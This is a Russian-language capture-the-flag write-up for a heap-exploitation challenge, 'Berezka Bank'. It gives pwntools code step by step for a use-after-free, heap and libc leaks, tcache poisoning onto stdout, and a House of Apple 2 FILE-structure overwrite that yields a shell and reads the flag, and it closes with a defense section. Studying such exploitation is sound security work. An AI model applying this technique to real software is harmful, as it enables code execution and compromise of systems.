# Банк Березка

| | |
|---|---|
| **Платформа / Событие** | cybersec-in-fintech-2026 |
| **Категория** | pwn |
| **Сложность** | Сложный (200XP) |
| **Статус** | done |
| **Дата решения** | 04.12.2026 |
| **Сервис** | nc 89.108.127.99 8103 |
| **Ссылка на таск** | NOURL |

## TL;DR

Суть таска:
1. реестр платёжных поручений: revoke освобождает буфер, но оставляет указатель в реестре (UAF);
2. audit читает память освобождённого чанка: утечки кучи и libc;
3. amend разрешает ровно одну запись в освобождённый чанк: отравление tcache и malloc поверх `_IO_2_1_stdout_`;
4. подмена FILE-структуры stdout по схеме House of Apple 2: следующий printf процесса исполняет `system(" sh")`, в шелле читаем флаг.

**Флаг:** `CTF365{b3r3zk4_b4nk_h0u53_0f_4ppl3_2_y0u_@re_c00l}`

Цепочка в одной строке: `revoke = free без зануления` -> `audit = чтение freed (heap, затем libc)` -> `amend x1 = запись в freed` -> `tcache[0xf0] = &_IO_2_1_stdout_` -> `fake FILE` -> `printf = system(" sh")` -> флаг.

## Recon

Нам дан сервис `nc 89.108.127.99 8103` и архив. Состав архива:

```console
$ unzip -l task_pwn_berezka.zip
build_docker.sh        сборка и запуск docker-контейнера
chall                  бинарь сервиса (не стрипнут)
Dockerfile             ubuntu + socat, сервис на 1337 от пользователя ctf
flag.txt               заглушка для локального прогона
ld-linux-x86-64.so.2   приложенный лоадер
libc.so.6              приложенный glibc
```

Приложенные ld и libc отвечают на вопрос "какой glibc у цели" ещё до разведки:

```console
$ strings libc.so.6 | grep 'GNU C Library'
GNU C Library (Ubuntu GLIBC 2.44-1ubuntu2) stable release version 2.44.
```

Защиты бинарника проверяются одним readelf, без спецтулов:

```console
$ file chall
chall: ELF 64-bit LSB pie executable, x86-64, ..., not stripped

$ readelf -W -l chall | grep -E 'GNU_RELRO|GNU_STACK'
  GNU_STACK ... RW          # NX: стек не исполняемый
  GNU_RELRO ... R           # RELRO есть

$ readelf -W -d chall | grep -E 'BIND_NOW|FLAGS_1'
 (FLAGS)   BIND_NOW         # RELRO полный: GOT read-only
 (FLAGS_1) Flags: NOW PIE   # PIE

$ readelf -W --dyn-syms chall | grep chk
 ... UND __stack_chk_fail@GLIBC_2.4    # канарейка
 ... UND __printf_chk@GLIBC_2.3.4      # _FORTIFY_SOURCE
```

Итог: PIE, NX, canary, Full RELRO, FORTIFY. Все "современные защиты" из легенды на месте, значит маршрут лежит через кучу и данные libc.

Подключаемся и смотрим интерфейс:

```console
$ nc 89.108.127.99 8103
==========================================================
          Berezka Bank - Core Transaction Gateway
==========================================================
Authorized operator access only. All actions are logged.
Enter Operator / Auditor Identifier: operator
[*] Session initialized for Operator: operator

--- Gateway Operations ---
[1] Create payment order
[2] Revoke payment order
[3] Audit order details
[4] Amend order requisites
[5] Terminate session
Select action >
```

_Скриншот `recon.png` — добавить файл в папку таска._

(скрин: окно терминала с баннером и меню; все пять пунктов читаются)

Ошибочные строки из бинарника дают подсказки про лимиты:

```console
$ strings chall | grep -E 'Max|quota|revoked'
[-] Register limit reached! (Max 10 active slots)
[-] Security quota exceeded: Max 5 revocations per session!
[-] Order has already been revoked!
[-] Security violation: Cannot re-modify revoked order!
[!] Warning: Direct modification of revoked record processed.
```

Последние две строки вместе - намёк: правку отозванной записи сервис разрешает, но как-то ограничивает. Сколько лимитов на самом деле - покажет дизасм (спойлер: текст врёт и про 10 слотов, и про 5 отзывов).

## Steps

### 1. Реестр в дизасме: где именно логический дефект

Бинарь не стрипнут, имена функций на месте:

```console
$ nm chall | grep ' T '
00000000001180 T main
00000000001750 T create_order
00000000001900 T revoke_order
00000000001970 T audit_order
00000000001a40 T amend_order
000000000015c0 T welcome

$ objdump -d -M intel --no-show-raw-insn chall > chall.asm
```

Глобальные переменные (адреса видны в дизасме):

| Адрес | Имя | Смысл |
|---|---|---|
| 0x4060 | uaf_write_uses | счётчик правок отозванной записи |
| 0x4064 | revoke_count | счётчик отзывов |
| 0x4080 | is_revoked[8] | флаги отзыва по слотам |
| 0x40a0 | order_sizes[8] | размер буфера каждого заказа |
| 0x40e0 | orders[8] | указатели на буферы |
| 0x4120 | auditor_name | malloc(0x1000), имя оператора |

Правила операций из дизасма каждой функции:

- create: первый нулевой слот из 8 (цикл `cmp rbx,0x8`; текст "Max 10" врёт); размер строго 1..0x500 (`lea edx,[rax-1]; cmp edx,0x4ff; ja` на size-1); `malloc(size)` и один `read(0, buf, size)` без цикла: вернётся сколько пришло за один вызов, лишний ввод останется в потоке;
- revoke: отказ при revoke_count > 3 (разрешено 4 отзыва за сессию, текст "Max 5" врёт); отказ при is_revoked[idx] != 0 (двойной free одного слота закрыт); `free(orders[idx])`; **указатель не зануляется**; is_revoked[idx] = 1, revoke_count++;
- audit: проверяет только `orders[idx] != 0`, флаг is_revoked не смотрит вовсе; `write(1, orders[idx], order_sizes[idx])` - отдаёт весь буфер, даже если он освобождён;
- amend: если запись отозвана, отказ при uaf_write_uses > 0, иначе uaf_write_uses++ (ровно одна правка за сессию); `read(0, orders[idx], order_sizes[idx])` - пишет в буфер, даже если он освобождён.

_Скриншот `fig1.png` — добавить файл в папку таска._

(скрин: revoke_order.part.0 в дизасматоре; в одном кадре должно быть видно: call free, затем is_revoked[idx] = 1 и revoke_count++, и отсутствие записи в orders[idx])

Вывод: классический UAF. free есть, а владения памятью после free приложение не теряет: чтение доступно всегда, запись - один раз за сессию. Это и есть "логический дефект в реестре" из описания таска.

Формат диалога с сервисом (пригодится дальше; в audit перед дампом идёт ANSI-сброс `\x1b[0m`, все числа вводятся строками через strtol):

```text
create:  "1", далее "Order payload size: " (число), "Transaction details: " (size байт)
revoke:  "2", далее "Order index: " (индекс), ответ "[*] Order #N revoked. Remaining quota: X/4"
audit:   "3", далее "Order index: " (индекс), ответ "[*] Order #N audit dump: " и сырые байты
amend:   "4", далее "Order index: " (индекс), "Updated transaction details: " (байты)
```

### 2. Локальный запуск и минимальный коннектор

Локально сервис запускается под приложенными ld и libc (флаг в архиве - заглушка):

```console
$ cd work
$ ./ld-linux-x86-64.so.2 --library-path . ./chall
```

Вариант "как на сервере": docker build по приложенному Dockerfile, socat на 1337.

Важно: все адреса ниже - из одного конкретного локального запуска; при каждом запуске и на удалённом сервере они свои. Ничего не хардкодится: каждая константа вычисляется из утечек шагов 4 и 5.

Для повтора по шагам удобен python REPL с pwntools и четырьмя обёртками над меню. Это коннектор к сервису, а не эксплойт:

```python
from pwn import *
context.log_level = 'error'
io = process(['./ld-linux-x86-64.so.2', '--library-path', '.', './chall'])
# io = remote('89.108.127.99', 8103)     # против удалённого сервиса

io.recvuntil(b'Identifier:')
io.sendline(b'operator')
io.recvuntil(b'Select action > ')

def create(size, data):                   # пункт 1
    io.sendline(b'1')
    io.sendlineafter(b'Order payload size: ', str(size).encode())
    io.sendafter(b'Transaction details: ', data)
    io.recvuntil(b'Select action > ')

def revoke(idx):                          # пункт 2
    io.sendline(b'2')
    io.sendlineafter(b'Order index: ', str(idx).encode())
    io.recvuntil(b'Select action > ')

def audit(idx, size):                     # пункт 3
    io.sendline(b'3')
    io.sendlineafter(b'Order index: ', str(idx).encode())
    io.recvuntil(b'audit dump: \x1b[0m')
    return io.recvn(size)

def amend(idx, data):                     # пункт 4
    io.sendline(b'4')
    io.sendlineafter(b'Order index: ', str(idx).encode())
    io.sendafter(b'Updated transaction details: ', data)
    io.recvuntil(b'Select action > ')
```

Пейлоады уходят через send одним пакетом без перевода строки: у create/amend буфер читается одним read(), который вернёт то, что пришло.

### 3. План и раскладка кучи

Почему маршрут такой:

- `__free_hook` и прочие хуки удалены из glibc начиная с 2.34;
- GOT read-only (Full RELRO) - перезапись GOT недоступна;
- переполнений нет: все read строго по размеру чанка;
- остаются данные libc, доступные на запись. `_IO_2_1_stdout_` - лучший кандидат: адрес вычисляется после утечки libc, выравнивание на 16 есть (нужно для выдачи из tcache), и программа сама дёргает stdout при каждом printf - триггер детерминированный, без выхода из процесса.

Раскладка кучи после первых четырёх create. Размер чанка = запрос + 0x10 заголовок, выравнивание на 0x10:

| Чанк | Запрос | Чанк | Смещение от начала кучи |
|---|---|---|---|
| tcache-структура | - | 0x290 | 0x0000 |
| auditor_name | 0x1000 | 0x1010 | 0x0290 |
| слот 0 (жертва) | 0x500 | 0x510 | 0x12a0 |
| слот 1 (заглушка) | 0x100 | 0x110 | 0x17b0 |
| слот 2 (A) | 0xe0 | 0xf0 | 0x18c0 |
| слот 3 (B) | 0xe0 | 0xf0 | 0x19b0 |

Указатель пользователя = чанк + 0x10. Между соседними пользовательскими указателями расстояние равно размеру чанка: s0 + 0x620 = A (0x510 + 0x110), A + 0xf0 = B. Первые два чанка детерминированы: tcache-структура создаётся libc до main, auditor_name - malloc(0x1000) в welcome до меню.

### 4. Утечка кучи: safe-linking раскрывается парой соседних чанков

Создаём четыре заказа, отзываем два чанка одного размера (сначала B, потом A) и читаем обоих:

```python
create(0x500, b'A'*16)     # слот 0: жертва для unsorted bin (шаг 5)
create(0x100, b'G'*16)     # слот 1: заглушка от слияния с top
create(0xe0,  b'C'*8)      # слот 2: чанк A
create(0xe0,  b'D'*8)      # слот 3: чанк B
revoke(3); revoke(2)       # tcache[0xf0]: B, затем A сверху
a = audit(2, 0xe0)         # содержимое freed A
b = audit(3, 0xe0)         # содержимое freed B
```

Откуда что берётся. Отзыв кладёт чанк в tcache - односвязный список на свой размер. glibc 2.32+ шифрует next (safe-linking): `stored = (адрес поля next >> 12) ^ next`. B освобождался первым при пустом списке, его next - NULL, в поле лежит mangled NULL, то есть `B >> 12`. A освобождался вторым, его next указывал на голову списка B: `(A >> 12) ^ B`.

A и B - соседи (0xf0 между чанками) и лежат на одной странице 4К, значит `A >> 12 == B >> 12`, и XOR двух значений сокращает множитель:

```python
a_next, b_next = u64(a[:8]), u64(b[:8])
B  = a_next ^ b_next        # 0x555002622445 ^ 0x000555557375
A  = B - 0xf0               # соседний чанк
H0 = A - 0x620              # чанк слота 0: A - 0x510 - 0x110
hex(B), hex(A), hex(H0)
```

Результат (реальные значения одного запуска):

```text
('0x555557375730', '0x555557375640', '0x555557375020')
```

Sanity-проверки в коде: A выровнен на 0x10 и лежит в разумном диапазоне. Второе слово дампа (key = 0x25cde6f380f6d80f) - ключ от double-free, в свежих glibc он рандомизирован на поток и адресов не даёт, но подтверждает, что чанк действительно в tcache.

### 5. Утечка libc: unsorted bin

Чанк 0x510 больше лимита tcache (запросы до 0x408), поэтому отзыв слота 0 уводит его в unsorted bin. Заглушка слота 1 нужна именно здесь: без неё чанк слота 0 при free слился бы с top-чанком, и unsorted bin остался бы пуст.

```python
revoke(0)
fd = u64(audit(0, 0x500)[:8])
libc = fd - 0x218ac8
hex(libc)
```

```text
'0x7f1201b95000'
```

Откуда 0x218ac8. Единственный чанк в unsorted bin хранит `fd = bk` = адрес головы этой корзины внутри main_arena, голова = main_arena + 0x60 (раскладка struct malloc_state: bins начинаются на 0x70, bin_at вычитает 0x10). Константа в dynsym не входит (libc стрипнут) и снимается один раз локально: сравниваем fd из дампа с базой libc из `/proc/<pid>/maps` (или `io.libs()` в pwntools) - разность и есть константа этого билда.

Смещения, нужные дальше, берутся из динамических символов libc:

```console
$ readelf -W --dyn-syms libc.so.6 | grep -E 'system@@|_IO_2_1_stdout_@@|_IO_wfile_jumps@@'
1066: 000000000005c5c0  ... FUNC ... system@@GLIBC_2.2.5
1620: 0000000000219580  ... OBJECT ... _IO_2_1_stdout_@@GLIBC_2.2.5
1931: 0000000000217228  ... OBJECT ... _IO_wfile_jumps@@GLIBC_2.2.5
```

```python
FAKE   = libc + 0x219580     # 0x7f1201dae580, _IO_2_1_stdout_
SYSTEM = libc + 0x05c5c0     # 0x7f1201bf15c0
VFJ    = libc + 0x217228     # 0x7f1201dac228, _IO_wfile_jumps
```

_Скриншот `fig2.png` — добавить файл в папку таска._

(скрин: python-сессия, где видны дампы audit шагов 4-5, значения a_next/b_next/fd и вычисленные A, B, H0, libc)

### 6. Отравление tcache: та самая одна правка

При выдаче из tcache glibc раскручивает next так: `next = (адрес поля >> 12) ^ stored`. Поле next чанка A лежит по адресу A, значит, чтобы следующим из списка вышел FAKE, в A надо записать `FAKE ^ (A >> 12)`:

```python
amend(2, p64(FAKE ^ (A >> 12)))
# 0x7f1201dae580 ^ 0x000555557375 = 0x7f17548f96f5
```

Это единственная разрешённая правка отозванной записи (uaf_write_uses стал 1, следующий такой amend получит отказ). Теперь tcache[0xf0]: голова A, за ней FAKE. FAKE оканчивается на 0x580 - выравнивание на 0x10 есть, проверка выдачи из tcache в свежих glibc пройдёт. Ключ double-free не мешает: ни один чанк не освобождается дважды.

Бюджет антифрода после этого шага: 3 отзыва из 4 разрешённых, 1 правка из 1. Ни один лимит не превышен.

### 7. Два malloc: забираем A и готовим чанк со структурами

```python
create(0xe0, b'\x00'*8)      # забирает A; голова списка теперь FAKE

store = bytearray(0x490)     # всё остальное - нули: занулённый скретч
def put(off, val): store[off:off+8] = p64(val)
put(0x118, 0)                # W._IO_write_base = 0
put(0x120, 0)                # W._IO_write_ptr  = 0
put(0x128, 0)                # W._IO_write_end  = 0
put(0x130, 0)                # W._IO_buf_base   = 0
put(0x1e0, H0 + 0x200)       # W._wide_vtable   = V
put(0x268, SYSTEM)           # V.__doallocate   = system
create(0x500, bytes(store))
```

Почему второй create попадает в чанк слота 0. Запрос 0x500 даёт чанк 0x510: это больше лимита tcache, malloc идёт в _int_malloc, а в unsorted bin лежит ровно один чанк того же размера - exact fit без разрезания. Адрес чанка слота 0 (H0) вычислен на шаге 4; в этом запуске H0 = 0x555557375020.

Откуда смещения внутри payload. Это мы выбираем сами, любое место внутри нашего чанка: W (структура `_IO_wide_data`) кладём на H0+0x100, V (фейковая wide-vtable) на H0+0x200, далее смещения считаются от них. Внутри `_IO_wide_data` поле `_IO_write_base` лежит на +0x18 (0x100+0x18 = 0x118), `_IO_buf_base` на +0x30 (0x130), `_wide_vtable` на +0xe0 (0x1e0); в jump-таблице слот `__doallocate` на +0x68 (0x200+0x68 = 0x268). Нули в хвосте payload - занулённый скретч, который дальше используется как `_lock` и область записи stdout.

### 8. malloc поверх _IO_2_1_stdout_ и fake FILE

```python
fake = bytearray(0xe0)
fake[0:8] = b' sh\x00\x00\x00\x00\x00'   # _flags = 0x00687320
def putf(off, val): fake[off:off+8] = p64(val)
putf(0x20, 0)                # _IO_write_base = 0
putf(0x28, H0 + 0x470)       # _IO_write_ptr: нулевой скретч
putf(0x30, H0 + 0x478)       # _IO_write_end: нулевой скретч
putf(0x88, H0 + 0x480)       # _lock: нулевой скретч
putf(0xa0, H0 + 0x100)       # _wide_data = W
putf(0xc0, 0)                # _mode = 0
putf(0xd8, VFJ)              # vtable = _IO_wfile_jumps

io.sendline(b'1')            # финальный create без helper-а, см. ниже
io.sendlineafter(b'Order payload size: ', str(0xe0).encode())
io.sendafter(b'Transaction details: ', bytes(fake))
# ничего не ждём: stdout теперь наш
```

tcache отдаёт FAKE, и 0xe0 байт пейлоада ложатся поверх реальной `_IO_2_1_stdout_`. Между выдачей и записью происходит один printf (приглашение Transaction details) - он идёт ещё через нетронутую структуру и ничего не ломает. Побочные эффекты выдачи из tcache безобидны: tcache_get занулит key (offset 8 - поле `_IO_read_ptr`) и запишет мусорную голову списка, но счётчик бина станет 0, и мусор никогда не извлечётся. Поэтому финальный create делается сырыми send-ами без ожидания: после подмены `Select action > ` уже не придёт, а helper бы завис на recvuntil.

Откуда смещения полей FILE. 0x20 `_IO_write_base`, 0x28 `_IO_write_ptr`, 0x88 `_lock`, 0xa0 `_wide_data`, 0xc0 `_mode` - фиксированная раскладка `struct _IO_FILE` в glibc; 0xd8 - vtable из `_IO_FILE_plus` (FILE плюс указатель на jump-таблицу в конце). Проверяется прямо в заголовках glibc:

```console
$ grep -n '_IO_write_base\|_IO_write_ptr\|_lock\|_wide_data\|_mode' \
      /usr/include/x86_64-linux-gnu/bits/types/struct_FILE.h
58:  char *_IO_write_base;
59:  char *_IO_write_ptr;
84:  _IO_lock_t *_lock;
95:  struct _IO_wide_data *_wide_data;
99:  int _mode;
```

Зачем каждое поле (это полный список условий House of Apple 2):

- `_flags` = " sh\0" (0x00687320): сброшены биты `_IO_LINE_BUF` (0x2), `_IO_NO_WRITES` (0x8), `_IO_CURRENTLY_PUTTING` (0x800) - проверки пути wfile проходят; та же строка станет аргументом system;
- `_IO_write_base` = 0 и `W._IO_buf_base` = 0: гейты внутри `_IO_wfile_overflow` и `_IO_wdoallocbuf`;
- `_IO_write_ptr`/`_IO_write_end` в нулевой скретч: вывод уходит в нашу память, а не в чужие структуры;
- `_lock` в нулевой скретч: перед вызовом vtable-функции libc берёт FILE-лок, нужна записываемая нулевая память;
- vtable - настоящая `_IO_wfile_jumps`: `IO_validate_vtable` требует vtable внутри секции `__libc_IO_vtables`, внешнюю таблицу подделать нельзя - и не нужно, подделывается вложенная wide-vtable, которую никто не проверяет.

### 9. Триггер и шелл

create завершается printf-ом "[+] Payment order #6 successfully registered in ledger!" - и этот printf идёт через подменённую структуру:

1. printf зовёт слот `__xsputn` - это `_IO_wfile_xsputn` из настоящей таблицы `_IO_wfile_jumps`;
2. дальше `_IO_wdefault_xsputn` и `_IO_wfile_overflow`;
3. в overflow: биты `_flags` сброшены, `W._IO_write_base == 0` - вызывается `_IO_wdoallocbuf`;
4. там `W._IO_buf_base == 0` - вызывается `W._wide_vtable->__doallocate(fp)`, значение берётся из V+0x68 - это system;
5. вызов идёт с rdi = fp, а fp начинается со строки " sh\0".

Итог: `system(" sh")` - это `execve("/bin/sh", ["sh", "-c", " sh"])`, шелл наследует stdin соединения и читает команды от нас:

```python
io.sendline(b'echo PWNED; id; cat flag.txt')
io.recvuntil(b'PWNED')
io.recv(timeout=2)
```

Локальный прогон:

```console
echo PWNED; id; cat flag.txt
PWNED
uid=1001(z) gid=1001(z) groups=1001(z)
CFF365{FAKE_TEST_FLAG}
```

На удалённом сервисе тот же набор шагов с `io = remote('89.108.127.99', 8103)` отработал в одной сессии без ретраев:

```text
CTF365{b3r3zk4_b4nk_h0u53_0f_4ppl3_2_y0u_@re_c00l}
```

_Скриншот `fig3.png` — добавить файл в папку таска._

(скрин: терминал с выводом id и флагом)

Расход лимитов за сессию: 7 create из 8 слотов, 3 revoke из 4, 1 amend-after-revoke из 1, 3 audit.

## Why it works

Ментальная модель: чему именно приложение доверяло.

**1. Реестр доверял ненулевому указателю.** `orders[idx] != 0` означает "запись живая". После free указатель остаётся, и ни audit, ни amend не отличают занятый буфер от освобождённого. is_revoked - статус операции, а не контроль доступа к памяти: он блокирует только повторный revoke того же индекса. Класс - CWE-416.

**2. Антифрод доверял счётчикам.** "Одна правка отозванной записи" задумывалась как ограничитель ущерба, но одна запись в freed-чанк - это полный контроль над головой одного tcache-списка, а create с контролируемым содержимым превращает его в произвольную запись по вычисленному адресу. Атакующий не превышает ни одного лимита: 3 отзыва из 4, 1 правка из 1. Квота - это rate limiting, а не ownership.

**3. glibc доверяла метаданным своих списков.** Safe-Linking защищает только от незнания адреса чанка - знание добывается из двух соседних freed-чанков через XOR, позиция шифрования известна. Валидация vtable смотрит только на внешнюю таблицу FILE - используем настоящую, а подделываем невалидируемую вложенную wide-vtable.

Класс: UAF, поднятый до tcache poisoning (обход Safe-Linking через самоотношение списка), поднятый до FSOP (House of Apple 2: валидная внешняя vtable, невалидируемая wide-vtable, `system(fp)` со строкой в `_flags`).

## Defense

1. **Занулять указатель при отзыве.** В revoke_order после free: `orders[idx] = NULL; order_sizes[idx] = 0;`. Одна строка закрывает весь класс: audit и amend упираются в проверку "Order not found". Это единственный правильный фикс, всё остальное - эшелонирование.
2. **Не давать операций над отозванными записями.** Проверять is_revoked в audit; правку отозванной записи убрать как API-свойство. Если "исправление после отзыва" нужно продукту - создавать новую запись с копированием данных, старый буфер не трогать.
3. **Квоты оставить как rate limiting для операторов**, но не считать их защитой: они не восстанавливают владение памятью и в этой задаче атакующий укладывается в лимиты.
4. **Со стороны glibc тут уже включено всё возможное** (safe-linking, ключ tcache, проверка выравнивания выдачи, валидация vtable): каждый механизм предполагает, что атакующий не умеет читать и писать в freed-чанк. За это отвечает приложение, никакая версия libc от UAF в коде приложения не спасёт.

## Artifacts

- `exploit.py` - PoC: сборка шагов 4-9, remote по флагу --remote (пишется по шагам выше)
- `transcript.py` - прогон утечек шагов 4-5 с печатью дампов
- `recon.png` - баннер и меню сервиса
- `fig1.png` - revoke_order.part.0 в дизасматоре (free без зануления)
- `fig2.png` - утечки и вычисления шагов 4-5
- `fig3.png` - шелл и флаг
- `EXPLANATION.md` - теория по классам: UAF / tcache poisoning / FSOP

## References

- [Ian - House of Apple / FSOP: разбор цепочки и условий](https://ian.nl/blog/htb-love-letter-house-of-apple-fsop)
- [Niftic - Deep Dive into FSOP](https://niftic.ca/posts/fsop)
- [Check Point - Safe-Linking: fixing a 20-year-old problem](https://blog.checkpoint.com/security/safe-linking-fixing-a-20-year-old-problem-to-make-linux-exploitation-harder-for-threat-actor)
- [glibc malloc.c - реализация tcache и safe-linking](https://sourceware.org/git/?p=glibc.git;a=blob;f=malloc/malloc.c)
- [CWE-416: Use After Free](https://cwe.mitre.org/data/definitions/416.html)
